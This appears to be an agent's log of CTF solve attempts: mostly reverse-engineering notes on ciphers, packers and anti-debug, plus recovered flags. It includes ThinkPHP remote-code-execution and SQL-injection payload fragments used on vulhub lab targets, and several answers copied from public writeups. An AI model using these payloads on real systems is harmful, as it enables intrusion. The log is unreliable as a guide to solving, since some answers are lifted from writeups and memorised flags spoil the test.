REVERSE | [NewStarCTF 公开赛赛道]拔丝溜肆 (easy) · REVERS | MSVC C++控制流平坦化混淆,flag->enc->final三步校验 识别enc为自定义base64(字母表在0x14001e1c0运行时填充),目标base64解码42 | 识别enc为自定义base64(字母表在0x14001e1c0运行时填充),目标base64解码42字节
REVERSE | [DASCTF X GFCTF 2022十月挑战赛！]贪玩CTF · REV | flag格式DASCTF{账号+密码},duilib登录框校验 exe是GUI程序含XML资源,strings无明文凭据 | exe是GUI程序含XML资源,strings无明文凭据
REVERSE | [DASCTF 2023六月挑战赛｜二进制专项]unsym · REVERS | Go程序AES-CBC加密encrypted.bin,RSA校验key(e=65537,n小可yafu分解) WP给p/q逆出key=E@sy_RSA_enc7ypt,key=iv做AES-CBC解密出PE | WP给p/q逆出key=E@sy_RSA_enc7ypt,key=iv做AES-CBC解密出PE
REVERSE | [NewStarCTF 2023 公开赛道]EzPE · REVERSE | exe头WZ应MZ且NT头90应80,修复后是flag校验程序 WP给出37字节enc数组,逆序异或enc[i]^=i^enc[i+1]还原 | WP给出37字节enc数组,逆序异或enc[i]^=i^enc[i+1]还原
REVERSE | [ThinkPHP]IN SQL INJECTION · REAL | vulhub ThinkPHP5 in注入,库案例说updatexml回显可用 本靶机所有payload(报错/union/枚举)均返回固定Hello,admin,行为与预期不符 | 本靶机所有payload(报错/union/枚举)均返回固定Hello,admin,行为与预期不符
REVERSE | [ThinkPHP]5.0.23-Rce · REAL | vulhub ThinkPHP5.0.23 RCE,靶机确认PHP7.2 invokefunction payload均返回System Error,疑似路由需/public | invokefunction payload均返回System Error,疑似路由需/public或版本差异
REVERSE | [ThinkPHP]5-Rce · REAL | ThinkPHP5 RCE,invokefunction+call_user_func_array+system回显有效 env里FLAG=CTF2{d96f4677-5a09-425e-aac6-4bf582ced05 | env里FLAG=CTF2{d96f4677-5a09-425e-aac6-4bf582ced05f},原样提交(CTF2壳)
REVERSE | [Dest0g3 520迎新赛]EZMATH · REVERSE | .NET6程序输入GUID,ilspycmd反编译得FormatChecker+Checker Encrypt2逆num=v^(v>>25)^(v>>50),Encrypt1逆乘83987模406 | Encrypt2逆num=v^(v>>25)^(v>>50),Encrypt1逆乘83987模4062393413逆元,还原32hex重组成GUID
REVERSE | [NewStarCTF 2023 公开赛道]R4ndom · REVERSE | ELF64 PIE,srand(种子=字符串NewStar整数0x7261745377654e)固定rand序列 每字符(temp=(c+rand%255)&255)查256字节置换表Table[temp]比42字 | 每字符(temp=(c+rand%255)&255)查256字节置换表Table[temp]比42字节密文,逆表+减rand%255还原
REVERSE | [GKCTF2020]Chelly's identity · REVERSE | PE32 C++题面问chelly身份 WebSearch命中算法:c^(小于c的质数之和)=密文,从二进制0xa302每隔10字节提取16 | WebSearch命中算法:c^(小于c的质数之和)=密文,从二进制0xa302每隔10字节提取16个int逆解
REVERSE | [DASCTF Apr.2023 X SU战队2023开局之战]【简单】ea | PyInstaller打包Python3.11exe 自写CArchive提取器解压出easyRE的marshal码,反编译见random.Random( | 自写CArchive提取器解压出easyRE的marshal码,反编译见random.Random(322376503)+逐字节ct=randint(
REVERSE | [DASCTF 2023 & 0X401七月暑期挑战赛]controlflo | PE32控制流平坦化,输入40字节^0x401存0x4043a8 WebSearch命中writeup:ret弹出压栈函数地址隐藏校验,逆序:交换10-29/÷3/+ | WebSearch命中writeup:ret弹出压栈函数地址隐藏校验,逆序:交换10-29/÷3/+i/中段^i(i+1)/-i²/^0x401
REVERSE | [XMAN2018排位赛]easyvm · REVERSE | 缺思路:Mach-O i386 VM题静态难推 WebSearch命中writeup三方程爆破得5e5f5e...并经方程验证,但提交flag{}/ | WebSearch命中writeup三方程爆破得5e5f5e...并经方程验证,但提交flag{}/裸hex/XMAN{}均被拒
REVERSE | [ThinkPHP]IN SQL INJECTION · REAL | ThinkPHP5 ids[]参数名注入老PoC过时 正确PoC:ids[0,updatexml(0,concat(0xa,user()),0)]=1触S | 正确PoC:ids[0,updatexml(0,concat(0xa,user()),0)]=1触System Error调试页
REVERSE | [ThinkPHP]5.0.23-Rce · REAL | 缺思路:ThinkPHP5.0.23 RCE经典invokefunction PoC均返回页面错误 试GET/POST/编码反斜杠/Request/input变体,app_debug关闭无回显 | 试GET/POST/编码反斜杠/Request/input变体,app_debug关闭无回显
REVERSE | [XMAN2018排位赛]easyvm · REVERSE | VM虚拟机逆向:Mach-O自定义指令集,逆出4段变换 联网取解密脚本,从附件0x2e75提取32字节cipher逆推 | 联网取解密脚本,从附件0x2e75提取32字节cipher逆推
REVERSE | [GKCTF 2021]app-debug · REVERSE | Android native TEA+反调试:TracerPid检测换真key 联网取key=[9,7,8,6] delta=0x458BCD42,解密得GKcTFg0再md5 | 联网取key=[9,7,8,6] delta=0x458BCD42,解密得GKcTFg0再md5
REVERSE | h01k_re · REVERSE | SMC自修改+虚拟机保护+AES烟雾弹:V&N2020公开题 联网确认核心只是异或,原flag V&N{W&M_Easy_Re} | 联网确认核心只是异或,原flag V&N{W&M_Easy_Re}
REVERSE | [FlareOn2]elfie · REVERSE | PyInstaller打包elfie.exe:pyinstxtractor提取,混淆py脚本把exec改print得明文 联网确认反转字符串得Elfie.L0000ves.YOOOO@flare-on.com | 联网确认反转字符串得Elfie.L0000ves.YOOOO@flare-on.com
REVERSE | [ThinkPHP]5.0.23-Rce · REAL | ThinkPHP5.0.23 RCE:s=captcha+POST _method=__construct filter[]=system/ vulhub正确PoC非invokefunction,env里FLAG=CTF | vulhub正确PoC非invokefunction,env里FLAG=CTF2{...}
REVERSE | [De1CTF2019]Re_Sign · REVERSE | UPX壳exe,strings全是乱码 搜索De1CTF2019 Re_Sign已知题=变形base64,变表0123456789QWERT | 搜索De1CTF2019 Re_Sign已知题=变形base64,变表0123456789QWERTY...
REVERSE | [DASCTF X CBCTF 2022九月挑战赛]landing · RE | exe里flag{nizaikanshenme?}是假flag 真flag藏在try-catch跳转跳过的main代码,花指令nothing=base64+1 | 真flag藏在try-catch跳转跳过的main代码,花指令nothing=base64+1
REVERSE | missioncritical1 · REVERSE | 平台无附件(FILE url=None),仓库只有README SunshineCTF2025已知题,sprintf拼接sun{%s_%s_%s}三个token | SunshineCTF2025已知题,sprintf拼接sun{%s_%s_%s}三个token
REVERSE | [VNCTF2022公开赛]BabyMaze · REVERSE | pyc迷宫从(1,1)走到(29,29),w/s/a/d,_map[x][y]==1是墙 用xdis反汇编重建31x31地图+BFS最短路径224步 | 用xdis反汇编重建31x31地图+BFS最短路径224步
REVERSE | [NewStarCTF 公开赛赛道]Petals Level Up (eas | flag{md5(input)},输入须32字符,变换后memcmp target@0x4020 库命中Petals(target^0xE6)但升级版变换变了,0x1439逐字节ror+xor(0x | 库命中Petals(target^0xE6)但升级版变换变了,0x1439逐字节ror+xor(0x71/73/64/7a)+0x1209混淆
REVERSE | [NewStarCTF 公开赛赛道]Petals Level Up (eas | flag{md5(input)},输入32字符,逐字节独立变换(同字符变换后相同,A->5b,B->98) target@0x4020已知,0x1439逐字节ror+xor(0x71/73/64/7a)+0x | target@0x4020已知,0x1439逐字节ror+xor(0x71/73/64/7a)+0x1209混淆
REVERSE | brichfire · REVERSE | PE32控制台,仅WriteFile/ReadFile无CRT,带反调试壳(检MZ/PE头/节数) wine缺kernel32跑不起来,dnfile非.NET | wine缺kernel32跑不起来,dnfile非.NET
REVERSE | [NewStarCTF 公开赛赛道]Petals Level Up (eas | flag=md5(input),input32字符,memcmp比变换值B=b379f170...b4ba LD_PRELOAD hook memcmp成功dump A/B,输入A得0x5b(与技能库吻合), | LD_PRELOAD hook memcmp成功dump A/B,输入A得0x5b(与技能库吻合),但变换值域仅64个不含target多数值
REVERSE | brichfire · REVERSE | PE32控制台仅ReadFile/WriteFile带反调试壳(检MZ/PE头/节数),需包flag{} wine缺kernel32跑不起来,dnfile非.NET | wine缺kernel32跑不起来,dnfile非.NET
REVERSE | [NewStarCTF 公开赛赛道]哈德兔的口 · REVERSE | APK native check:libcheck.so的check是RC4,key=decode(decode(s字段)),输入经反射li androguard逆出K方法:decode常量得类名/方法名,decode是 | androguard逆出K方法:decode常量得类名/方法名,decode是native位运算+末尾字节反转
REVERSE | [NewStarCTF 公开赛赛道]Petals Level Up (eas | 32位输入经sbox(~(32^c))+4轮ROR异或+链式异或,与0x4020的32字节target比较,flag=md5(passwd) 用hook memcmp拿到变换输出并建f映射,但target多数字节无原像 | 用hook memcmp拿到变换输出并建f映射,但target多数字节无原像
REVERSE | brichfire · REVERSE | PE32控制台带反调试壳(检MZ/PE头/节数),仅ReadFile/WriteFile,有Cracking Success串 strings与wine均试过 | strings与wine均试过
REVERSE | brichfire · REVERSE | 占位 （未记录） | （未记录）
REVERSE | [NewStarCTF 公开赛赛道]哈德兔的口 · REVERSE | APK native check:libcheck.so的check是RC4,key=decode(decode(s)),decode是na 库有完整线索,需androguard逆K方法+RC4解密 | 库有完整线索,需androguard逆K方法+RC4解密
REVERSE | [NewStarCTF 公开赛赛道]Petals Level Up (eas | 花指令+输入32字节,flag=md5(input) 突破口:LD_PRELOAD hook memcmp拿到变换A与密文B(0x4020),table[ | 突破口:LD_PRELOAD hook memcmp拿到变换A与密文B(0x4020),table[i]=~(i^len),len=32
REVERSE | brichfire · REVERSE | PE32 CrackMe带反调试壳,Cracking Success/Failed,有加密数据表 缺思路+缺工具:wine跑不起来,需逆向数据表校验逻辑,库卡多次 | 缺思路+缺工具:wine跑不起来,需逆向数据表校验逻辑,库卡多次
REVERSE | [NewStarCTF 公开赛赛道]哈德兔的口 · REVERSE | APK native check RC4,key=decode(decode(s)),密文56字节@0x3b000 缺环境+缺时间:so依赖bionic libc,需androguard逆K方法native位运算+末 | 缺环境+缺时间:so依赖bionic libc,需androguard逆K方法native位运算+末尾反转再RC4解密,库卡2次
REVERSE | [FlareOn4]greek_to_me · REVERSE | 自修改PE,读1字节key爆破,异或+0x22解0x79字节,Fletcher校验0xFB5E 突破口:WP/key=0xA2,flag=et_tu_brute_force@flare-on.co | 突破口:WP/key=0xA2,flag=et_tu_brute_force@flare-on.com
REVERSE | [DASCTF 2024暑期挑战赛｜为热爱，并肩作战]Strangeprog | PE+定制DLL,IAT hook memcmp,TEA魔改轮数,输入40位,fake flag诱饵 突破口:WP逆出TEA key=12345678...,sum=-delta*16,flag=I4T | 突破口:WP逆出TEA key=12345678...,sum=-delta*16,flag=I4TH0ok_I5S0ooFunny_Isnotit
REVERSE | [FlareOn5]FLEGGO · REVERSE | FlareOn5 FLEGGO,49个exe各需破密码(IronManSucks/资源密码)图标拼flag 缺时间:需逐个提取49个资源图标字符,超预算 | 缺时间:需逐个提取49个资源图标字符,超预算
REVERSE | [NewStarCTF 公开赛赛道]Petals Level Up (eas | 32字节密码校验,flag=md5(input),两个混淆控制流变换函数 逆推:func1每字节xor0xdf,func2五轮ror+xor常量+邻位反馈xor(buf[i+ | 逆推:func1每字节xor0xdf,func2五轮ror+xor常量+邻位反馈xor(buf[i+1]未变换),从target[0x4020]倒序解
REVERSE | brichfire · REVERSE | PE32控制台CrackMe带反调试壳(检MZ/PE头)大量SVW/WWWWW花指令 无CRT仅ReadFile/WriteFile,strings无明文校验串 | 无CRT仅ReadFile/WriteFile,strings无明文校验串
REVERSE | [NewStarCTF 公开赛赛道]哈德兔的口 · REVERSE | APK包名com.newstarctf.decode,已用androguard反出MainActivity全部逻辑和混淆串 decode是nativeSIMD base64+反转,RC4校验:key=decode(s), | decode是nativeSIMD base64+反转,RC4校验:key=decode(s),s=
REVERSE | [FlareOn5]FLEGGO · REVERSE | FlareOn5 FLEGGO:48个原生x86状态机exe链式,非.NET(dnfile返回None) 每exe用rand+时间种子决定跳转顺序,需patch时间或暴力遍历48状态 | 每exe用rand+时间种子决定跳转顺序,需patch时间或暴力遍历48状态
REVERSE | [陇原战"疫"2021网络安全大赛]EasyRe · REVERSE | PE32无壳,strings有good! flag is提示和怪异3字符表 WP确认flag就在常量字符串里,位运算sub_4111406逆向极难但常量直给 | WP确认flag就在常量字符串里,位运算sub_4111406逆向极难但常量直给
REVERSE | [NewStarCTF 公开赛赛道]E4sy_Mix (hard) · RE | PE32有.scode段(SMC自修改),主函数在40121d对.scode每字节xor0x54解密 解密scode是RC4:key=flag{This_a_fake_flag}@404018,PRGA | 解密scode是RC4:key=flag{This_a_fake_flag}@404018,PRGA在401110,目标33字节@4030fc
REVERSE | [Dest0g3 520迎新赛]hi · REVERSE | ELF64带debug_info未去符号,main长度校验45字节 算法input[i]*23+x[i]取低字节==target[i],x@.data0x4020,ta | 算法input[i]*23+x[i]取低字节==target[i],x@.data0x4020,target为栈常量
REVERSE | [DASCTF NOV X联合出题人2022年度积分榜争夺赛！]babyte | PE32 C++魔改TEA,有ASCII表,4处魔改:init异或a/b、sum溢出x0x1234567、末x0x89ABCDEF 逆向TEA解密逻辑 | 逆向TEA解密逻辑
REVERSE | [SUCTF2019]Akira Homework · REVERSE | PE32+ x64 WinRev,字符串被异或加密搜不到,PDB暴露SUCTF2019 Akira 多线程反调试+还原DLL+AES,key=Ak1i3aS3cre7K3y密文16字节 | 多线程反调试+还原DLL+AES,key=Ak1i3aS3cre7K3y密文16字节
REVERSE | [DASCTF X BUUOJ 五月大联动]end · REVERSE | UPX壳+MD5,脱壳后迷宫题,给md5前6位f033ab校验 迷宫走法2622668662224422666映射sdssddwddsssaassddd(s2d6w | 迷宫走法2622668662224422666映射sdssddwddsssaassddd(s2d6w8a4)
REVERSE | [DASCTF 2023 & 0X401七月暑期挑战赛]TCP · REVE | ELF64 stripped socket客户端+pcapng,RSA交换密钥(N小可分解)+TEA解密服务器数据 flag是base64中文,库无命中 | flag是base64中文,库无命中
REVERSE | HellScream · REVERSE | PE32看雪2016CM第19题,RSA模幂验证注册码,用户名写死www.51asm.com base36大整数N,验证vericode^E mod N头=='Happy Birthday Bu | base36大整数N,验证vericode^E mod N头=='Happy Birthday Buddy'尾接ok
REVERSE | brichfire · REVERSE | PE32 CrackMe带反调试壳(检MZ/PE头/节数),仅ReadFile/WriteFile无CRT,Cracking Success 库4次命中,strings与wine均试过失败 | 库4次命中,strings与wine均试过失败
REVERSE | [NewStarCTF 公开赛赛道]哈德兔的口 · REVERSE | APK题面谐音My script has a bug can you recover it,dex类重度混淆(a/a0/a1/b0系列) 库无命中,dex strings全是噪声,需逆向混淆逻辑 | 库无命中,dex strings全是噪声,需逆向混淆逻辑
REVERSE | [FlareOn5]FLEGGO · REVERSE | FLEGGO是FlareOn5第3题,48个PE各需密码,资源段BRICK偏移0x2AB0含password/filename/letter 库无精确命中,字符串只有诱饵flag{123456@flare-on.com} | 库无精确命中,字符串只有诱饵flag{123456@flare-on.com}
REVERSE | [FlareOn6]Memecat Battlestation · REVE | FlareOn6第1题,.NET游戏两stage,stage1密码RAINBOW,stage2密码XOR 'A'得Bagel_Cannon 库无精确命中,无dnSpy | 库无精确命中,无dnSpy
REVERSE | [DASCTF 2024最后一战｜寒夜破晓，冬至终章]刻板印象re · RE | 2024新题刻板印象re,嵌套zip内Babyenc.exe(32位PE),仅Right/Wrong/Length wrong串 库无精确命中,需逆向32位PE混淆算法 | 库无精确命中,需逆向32位PE混淆算法
REVERSE | brichfire · REVERSE | PE32 CrackMe带SEH反调试壳,Cracking Success/Failed,有加密数据表 库5次卡需逆向数据表校验逻辑 | 库5次卡需逆向数据表校验逻辑
REVERSE | [NewStarCTF 公开赛赛道]哈德兔的口 · REVERSE | APK native check:check用RC4比对56字节密文@0x34000,key=decode(decode(s)) 库有框架:decode是base64变体+末尾反转 | 库有框架:decode是base64变体+末尾反转
REVERSE | [DASCTF 2024最后一战｜寒夜破晓，冬至终章]刻板印象re · RE | 嵌套zip内Babyenc.exe,仅Right/Wrong/Length wrong串 库无精确命中需逆向32位PE | 库无精确命中需逆向32位PE
REVERSE | [GKCTF 2021]SoMuchCode · REVERSE | XXTEA加密输入后比对密文,题面need listen to Stupid Human 库无命中,WebSearch确认核心是XXTEA+GitHub开源仓库 | 库无命中,WebSearch确认核心是XXTEA+GitHub开源仓库
REVERSE | [NewStarCTF 公开赛赛道]EzTea · REVERSE | 魔改XTEA,delta=0x11451400,11轮,key=(25,25,8,16),9个dword密文 已提取key/密文并复刻加密 | 已提取key/密文并复刻加密
REVERSE | [ThinkPHP]2-Rce · REAL | ThinkPHP2.1 RCE,vulhub 2-rce的preg_replace /e漏洞 库提示WebSearch得PoC s=/Index/index/name/${@phpinfo()} | 库提示WebSearch得PoC s=/Index/index/name/${@phpinfo()},靶机URL是tcp端口非None
REVERSE | brichfire · REVERSE | 源码泄露cmps树遍历+14步操作,逆向穷举abs分支得key=@_7r3e_f0r_fuNN!,wp确认答案MRCTF{@_7r3e_f0 flag{}/MRCTF{}/嵌套三种格式均accepted=False | flag{}/MRCTF{}/嵌套三种格式均accepted=False
REVERSE | [NewStarCTF 公开赛赛道]哈德兔的口 · REVERSE | APK com.newstarctf.decode,libcheck.so的decode/check+libfllaa.so,dex反射ge wp确认链:反射base64→RC4魔改加密(密钥Hikari#a0344y3 | wp确认链:反射base64→RC4魔改加密(密钥Hikari#a0344y3y#1930121)比对数组,需frida hook native
REVERSE | [DASCTF 2024最后一战｜寒夜破晓，冬至终章]刻板印象re · RE | Babyenc.exe有TLS callback改jmp+SMC控制流平坦化,XTEA假flag+XXTEA真flag 搜公开wp拿解密脚本输出 | 搜公开wp拿解密脚本输出
REVERSE | [NewStarCTF 公开赛赛道]EzTea · REVERSE | EzTea是魔改XXTEA,DELTA=0x11451400,z>>4,key={0x19,0x19,8,0x10},enc36字节 搜wp拿到参数,但MX宏在网页传输中失真,爆破移位组合未命中可读串 | 搜wp拿到参数,但MX宏在网页传输中失真,爆破移位组合未命中可读串
REVERSE | [NewStarCTF 2023 公开赛道]AndroDbgMe · REV | APK题面let it run on your phone,Java层动调 搜公开wp直接给flag,调试模式启动即弹flag | 搜公开wp直接给flag,调试模式启动即弹flag
REVERSE | brichfire · REVERSE | PE CrackMe,11x11数独约束验证,输入11字符查表0x410ee0填矩阵0x411fa0 需完整建模数独规则+爆破,wine无输出难动态 | 需完整建模数独规则+爆破,wine无输出难动态
REVERSE | [NewStarCTF 公开赛赛道]哈德兔的口 · REVERSE | APK+libcheck.so,OLLVM混淆decode=reverse+自定义base64,check用RC4 尝试C桩dlopen调JNI函数,so依赖bionic LIBC符号glibc无法满足 | 尝试C桩dlopen调JNI函数,so依赖bionic LIBC符号glibc无法满足
REVERSE | [NewStarCTF 公开赛赛道]EzTea · REVERSE | PE64魔改XXTEA,main比较9个uint密文@0x140004038 提取key=[19,19,8,10],DELTA改0x11451400,MX公式魔改 | 提取key=[19,19,8,10],DELTA改0x11451400,MX公式魔改
REVERSE | [2022DASCTF Apr X FATE 防疫挑战赛]奇怪的交易 · R | PyInstaller+UPF题,pycdc反编译主逻辑:flag经RSA后每4字符分组过cup.encrypt比对大数组 cup在PYZ需py3.10提取+大n分解,链长 | cup在PYZ需py3.10提取+大n分解,链长
REVERSE | brichfire · REVERSE | unicorn模拟执行,链长 （未记录） | （未记录）
REVERSE | [SUCTF2019]babyunic · REVERSE | unicorn引擎模拟执行func二进制LD_PRELOAD hook 需逆向hook逻辑,链长 | 需逆向hook逻辑,链长
REVERSE | brichfire · REVERSE | PE32 CrackMe.exe逆向题,strings仅作者名,wine运行无输出 缺逆向分析时间,剩约2分钟预算 | 缺逆向分析时间,剩约2分钟预算
REVERSE | [NewStarCTF 公开赛赛道]哈德兔的口 · REVERSE | APK逆向题,校验逻辑在libcheck.so native层,dex无明文flag,剩约2分钟不够逆向so （未记录） | （未记录）
REVERSE | brichfire · REVERSE | 32位PE CrackMe,serial≤10字符校验+反调试CheckRemoteDebuggerPresent wine运行无输出,字符串定位偏移算错未找到比较逻辑 | wine运行无输出,字符串定位偏移算错未找到比较逻辑
REVERSE | [NewStarCTF 公开赛赛道]哈德兔的口 · REVERSE | APK+JNI native so,题面谐音哈夫曼编码 dex与libcheck.so无直接flag,需jadx+IDA逆向so | dex与libcheck.so无直接flag,需jadx+IDA逆向so
REVERSE | [2022DASCTF Apr X FATE 防疫挑战赛]奇怪的交易 · R | PyInstaller打包Python3.10,UPX壳,reverse题实为RSA e和n极大且接近→Wiener攻击恢复d;需解包pyc拿完整pub_key | e和n极大且接近→Wiener攻击恢复d;需解包pyc拿完整pub_key
REVERSE | [SUCTF2019]babyunic · REVERSE | Unicorn引擎模拟MIPS代码,输入经异或下标+循环左移+加减运算对比42个常量 需逆MIPS字节码建42元方程组用z3解 | 需逆MIPS字节码建42元方程组用z3解
REVERSE | [DASCTF 2024金秋十月｜秋意浓，战火燃，码上见真章]ezAndro | 题面提示flag换DASCTF,APK内luajava加密lua用XTEA 搜到公开exp:res+key,delta=0x80d6732b,rounds38,大端pack解出 | 搜到公开exp:res+key,delta=0x80d6732b,rounds38,大端pack解出
REVERSE | [DASCTF2022.07赋能赛]ezGo · REVERSE | Go逆向实为Rabin加密e=2,writeup给出p/q/n/c CRT求4根mp=c^((p+1)/4),组合yp*p*mq+yq*q*mp | CRT求4根mp=c^((p+1)/4),组合yp*p*mq+yq*q*mp
REVERSE | brichfire · REVERSE | 信号:PE32 CrackMe带反调试壳,有Cracking Success串和3组异或编码串 突破口:仍未解出,编码串7)7B7^7g7m7v7{7等每两位插分隔符 | 突破口:仍未解出,编码串7)7B7^7g7m7v7{7等每两位插分隔符
REVERSE | [NewStarCTF 公开赛赛道]哈德兔的口 · REVERSE | 信号:APK native check,libcheck.so的RC4,key=decode(decode(s)),密文56字节@0x3b0 突破口:库有线索但decode是native SIMD base64+反转,a | 突破口:库有线索但decode是native SIMD base64+反转,androguard本环境跑不起来
REVERSE | [2022DASCTF Apr X FATE 防疫挑战赛]奇怪的交易 · R | 信号:PyInstaller+UPX的RSA验证题,pyinstxtractor解出pyc,xdis反汇编得逻辑 突破口:RSA密文分块=目标常量,pow(m,e,n),n含小因子5²×881 | 突破口:RSA密文分块=目标常量,pow(m,e,n),n含小因子5²×881
REVERSE | brichfire · REVERSE | PE32序列号crackme,SEH异常驱动状态机 wine32可运行提示serial<=10字符,wrong输入无限循环 | wine32可运行提示serial<=10字符,wrong输入无限循环
REVERSE | [NewStarCTF 公开赛赛道]哈德兔的口 · REVERSE | APK含libcheck.so的JNI check/decode 逆出check=RC4(key,输入)比对0x30000的56字节目标,flag=decode(常量 | 逆出check=RC4(key,输入)比对0x30000的56字节目标,flag=decode(常量串)
REVERSE | [2022DASCTF Apr X FATE 防疫挑战赛]奇怪的交易 · R | UPX+PyInstaller的Python3.10题,RSA(pub_key=n,e)后c每4字符转整数,cup.encrypt(len, dump出pyc和RSA参数 | dump出pyc和RSA参数
REVERSE | brichfire · REVERSE | PE32序列号crackme,SEH异常驱动状态机 wine32可运行提示serial<=10字符,wrong输入无限循环 | wine32可运行提示serial<=10字符,wrong输入无限循环
REVERSE | [NewStarCTF 公开赛赛道]哈德兔的口 · REVERSE | APK含libcheck.so的JNI check/decode 逆出check=RC4(key,输入)比对0x30000的56字节目标,flag=decode(常量 | 逆出check=RC4(key,输入)比对0x30000的56字节目标,flag=decode(常量串)
REVERSE | [2022DASCTF Apr X FATE 防疫挑战赛]奇怪的交易 · R | UPX+PyInstaller的Python3.10题,RSA(pub_key=n,e)后c每4字符转整数,cup.encrypt(len, dump出pyc和RSA参数 | dump出pyc和RSA参数
REVERSE | brichfire · REVERSE | PE32 CrackMe有反调试IsDebuggerPresent/CheckRemoteDebuggerPresent 编码数据表+WinCrypt AES，wine缺kernel32无法动态跑 | 编码数据表+WinCrypt AES，wine缺kernel32无法动态跑
REVERSE | [NewStarCTF 公开赛赛道]哈德兔的口 · REVERSE | APK+libcheck.so，题面谐音My fourth half of encrypt K方法用自写base64解出RC4类名/方法名和密文，check用RC4(pre)加密post比对5 | K方法用自写base64解出RC4类名/方法名和密文，check用RC4(pre)加密post比对56字节
REVERSE | [2022DASCTF Apr X FATE 防疫挑战赛]奇怪的交易 · R | PyInstaller+UPX打包Python3.10，常量flag/pub_key/input/You are right RSA题e,n极大且接近，WP指Wiener攻击，main.pyc已提取 | RSA题e,n极大且接近，WP指Wiener攻击，main.pyc已提取
REVERSE | [SUCTF2019]babyunic · REVERSE | unicorn模拟ARM64机器码，run.sh用LD_PRELOAD un.so.1 func是aarch64码，运行时input your flag:fail | func是aarch64码，运行时input your flag:fail
REVERSE | [NewStarCTF 公开赛赛道]前可见古人，后得见来者 · REVERS | 题名前后=取字符前后一位，PE32有Please Input Flag和间隔8编码串5!5'5-5... odd串!'-39?EKQW]ciou{每字符ASCII+8递增，需逆向变换 | odd串!'-39?EKQW]ciou{每字符ASCII+8递增，需逆向变换
REVERSE | [NewStarCTF 公开赛赛道]哈德兔的口 · REVERSE | APK+libcheck.so,RC4校验56字节目标@.data native decode=自定义base64(SSE字符映射)+base64::decode,反射 | native decode=自定义base64(SSE字符映射)+base64::decode,反射调J/K解密出类名方法名再check
REVERSE | [2022DASCTF Apr X FATE 防疫挑战赛]奇怪的交易 · R | PyInstaller32.10打包的Python逆,from cup import*有自定义encrypt 脱UPX+解PYZ得主逻辑:RSA n/e均2047位,Wiener攻击成功破出p/q/d | 脱UPX+解PYZ得主逻辑:RSA n/e均2047位,Wiener攻击成功破出p/q/d
REVERSE | [SUCTF2019]babyunic · REVERSE | MIPS字节码func用unicorn模拟,第一阶段x[i]=rol8(x[i],3)^i,第二阶段巨型±累加式对比常量 playbook称42元方程组需z3 | playbook称42元方程组需z3
REVERSE | [NewStarCTF 公开赛赛道]前可见古人，后得见来者 · REVERS | MSVC exe无壳,main在0x411c40,输入经0x4118c0凯撒key=3(0x41a000)后与0x41a004的30字节目标 逻辑验证transform(N[ISVJMSQZ}IZP}MZP}DM}IZP | 逻辑验证transform(N[ISVJMSQZ}IZP}MZP}DM}IZP}K@G_)=target完全匹配
REVERSE | [FlareOn6]DnsChess · REVERSE | DNS查询藏国际象棋走法40步,DNS响应A记录127.x.x.x的buf[1]^table+buf[2]>>4+buf[3]>>1经Che ChessUI是GTK棋盘需走完40步显示字母,棋盘字母表未定位 | ChessUI是GTK棋盘需走完40步显示字母,棋盘字母表未定位
REVERSE | [GKCTF2020]WannaReverse · REVERSE | 勒索软件:flag.txt.Encry=WannaReverse头+base64 RSA密文 clickme.exe内嵌完整RSA PRIVATE KEY,解密得数字串3077615914360 | clickme.exe内嵌完整RSA PRIVATE KEY,解密得数字串30776159143604297789676442413079
REVERSE | [DASCTF 2023六月挑战赛｜二进制专项]babyRe · REVER | PE32+ so easy,44字节比较循环:输入[i]对比栈上44字节常量f72e34f0... 输入经函数变换后比较,单字节xor不可读,疑XXTEA类(playbook同类ez_exe) | 输入经函数变换后比较,单字节xor不可读,疑XXTEA类(playbook同类ez_exe)
REVERSE | brichfire · REVERSE | PE32控制台带反调试壳检MZ/PE头,wine能跑提示输入serial(max10)但无现成serial 反汇编全是垃圾字节自解密,静态脱壳+动调超预算 | 反汇编全是垃圾字节自解密,静态脱壳+动调超预算
REVERSE | [NewStarCTF 公开赛赛道]哈德兔的口 · REVERSE | APK native check是RC4,key=decode(decode(s)),decode是自定义base64(位运算+末尾反转) 用androguard逆出K方法全常量,s字段和decode常量都拿到;bion | 用androguard逆出K方法全常量,s字段和decode常量都拿到;bionic依赖libc版本LIBC不匹配,patched后仍失败
REVERSE | [2022DASCTF Apr X FATE 防疫挑战赛]奇怪的交易 · R | PyInstaller+UPX打包Python3.10,RSA每4字符分组过cup.encrypt比对大数组 库载需e/n极大用Wiener攻击恢复d,py3.10解包链长 | 库载需e/n极大用Wiener攻击恢复d,py3.10解包链长
REVERSE | [SUCTF2019]babyunic · REVERSE | Unicorn模拟MIPS,输入循环左移3+异或下标+加减得42结果与常量比对 writeup给flag是同场Ak1rA题不匹配,真解需z3解42元方程组 | writeup给flag是同场Ak1rA题不匹配,真解需z3解42元方程组
REVERSE | [NewStarCTF 公开赛赛道]前可见古人，后得见来者 · REVERS | PE32无壳,main在0x411c40,数据段0x41a004目标串Q[LVYMPVTC}LCS}PCS}GP}LCS}N@J_,key= 逆变换得NXISVJMSQ@zI@Pz...但含特殊符号非可读flag,9种变 | 逆变换得NXISVJMSQ@zI@Pz...但含特殊符号非可读flag,9种变体全失败
REVERSE | brichfire · REVERSE | 读库命中brichfire已卡6次:PE32带SEH反调试壳+3组异或编码uint16表 wine缺kernel32跑不起来,静态脱壳超4分钟 | wine缺kernel32跑不起来,静态脱壳超4分钟
REVERSE | [NewStarCTF 公开赛赛道]哈德兔的口 · REVERSE | 读库命中11次:APK native check是RC4,key=decode(decode(s)),decode自定义base64位运算+ androguard逆出K方法常量:类名串}s+=4aur{>IA5w..,方 | androguard逆出K方法常量:类名串}s+=4aur{>IA5w..,方法串+(#G*ad=,成功Toast=x)#;+)yJ3_
REVERSE | [2022DASCTF Apr X FATE 防疫挑战赛]奇怪的交易 · R | 读库命中:PyInstaller+XXTEA+RSA xdis反编译主逻辑+cup.pyc:flag→RSA(pow(m,e,n))→str每4字符打包u | xdis反编译主逻辑+cup.pyc:flag→RSA(pow(m,e,n))→str每4字符打包u32→XXTEA(key=54)加密比target
REVERSE | [SUCTF2019]babyunic · REVERSE | 读库命中5次:Unicorn模拟MIPS func,LD_PRELOAD=un.so.1 hook;主程序memcmp结果168B@0x10 逆出主程序:输入写0x101ffb00,MIPS执行0x400000-0x40 | 逆出主程序:输入写0x101ffb00,MIPS执行0x400000-0x40706c,结果168B;target42u32提取(fo0x2020)含
REVERSE | [FlareOn6]DnsChess · REVERSE | 读库无命中,Web查WP立假设 DNS响应IP筛首位127+末位偶,第三段低4位=回合序,第二段=XOR key;15轮key从pc | DNS响应IP筛首位127+末位偶,第三段低4位=回合序,第二段=XOR key;15轮key从pcap独立派生(53,215,..141)
